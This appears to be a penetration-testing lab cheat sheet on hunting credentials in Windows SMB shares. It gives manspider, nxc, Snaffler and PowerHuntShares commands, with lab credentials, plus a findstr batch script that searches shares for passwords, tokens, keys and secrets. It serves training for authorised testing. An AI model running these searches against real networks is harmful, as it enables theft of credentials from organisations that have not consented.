# Things To Look For
- GPP Credentials
- User naming convention disclosure
- Password policy disclosure
- Files with text credentials
## Enumeration Tips
- Look for keywords within files such as `passw`, `user`, `token`, `key`, and `secret`.
- Search for files with extensions commonly associated with stored credentials, such as `.ini`, `.cfg`, `.env`, `.xlsx`, `.ps1`, and `.bat`.
- Watch for files with "interesting" names that include terms like `config`, `user`, `passw`, `cred`, or `initial`.
- If you're trying to locate credentials within the `INLANEFREIGHT.LOCAL` domain, it may be helpful to search for files containing the string `INLANEFREIGHT\`.
# From Linux
Use manspider to search all files containing "`passw`":
```shell-session
manspider 10.129.234.121 -c 'passw' -u 'mendres' -p 'Inlanefreight2025!'
```
Use nxc to search for all files containing  "`passw`":
```shell-session
nxc smb 10.129.234.121 -u mendres -p 'Inlanefreight2025!' --spider IT --content --pattern "passw"
```
# From Windows
Look for credentials with snaffler:
```bash
Snaffler.exe -s -d inlanefreight.local -o snaffler.log -v data
```
Specific target with output log and users:
```
Snaffler.exe -s -o snaffler_output.log -d test.local -c <ip> -u 
```
- `-u` retrieves a list of users from Active Directory and searches for references to them in files
- `-i` and `-n` allow you to specify which shares should be included in the search
Set up and change variables if needed:
```
set DOMAIN=INLANEFREIGHT
set SHARE=\\FILESERVER01\Shared
set OUT=C:\cred_hunt
mkdir %OUT%

dir %SHARE% /s /b | findstr /i "config user passw cred initial .ini .cfg .env .xlsx .ps1 .bat" > %OUT%\interesting_files.txt


findstr /s /i /n /p ^
"passw user token key secret cred %DOMAIN%\\" ^
%SHARE%\*.ini %SHARE%\*.cfg %SHARE%\*.env %SHARE%\*.ps1 %SHARE%\*.bat ^
> %OUT%\content_hits.txt


dir %SHARE%\*.xlsx /s /b > %OUT%\xlsx_files.txt

findstr /s /i /n /p "passw user token key secret cred %DOMAIN%\\" %SHARE%\*.* > %OUT%\all_hits.txt
```
Use PowerHuntShares:
```powershell-session
Invoke-HuntSMBShares -Threads 100 -OutputDirectory c:\Users\Public
```
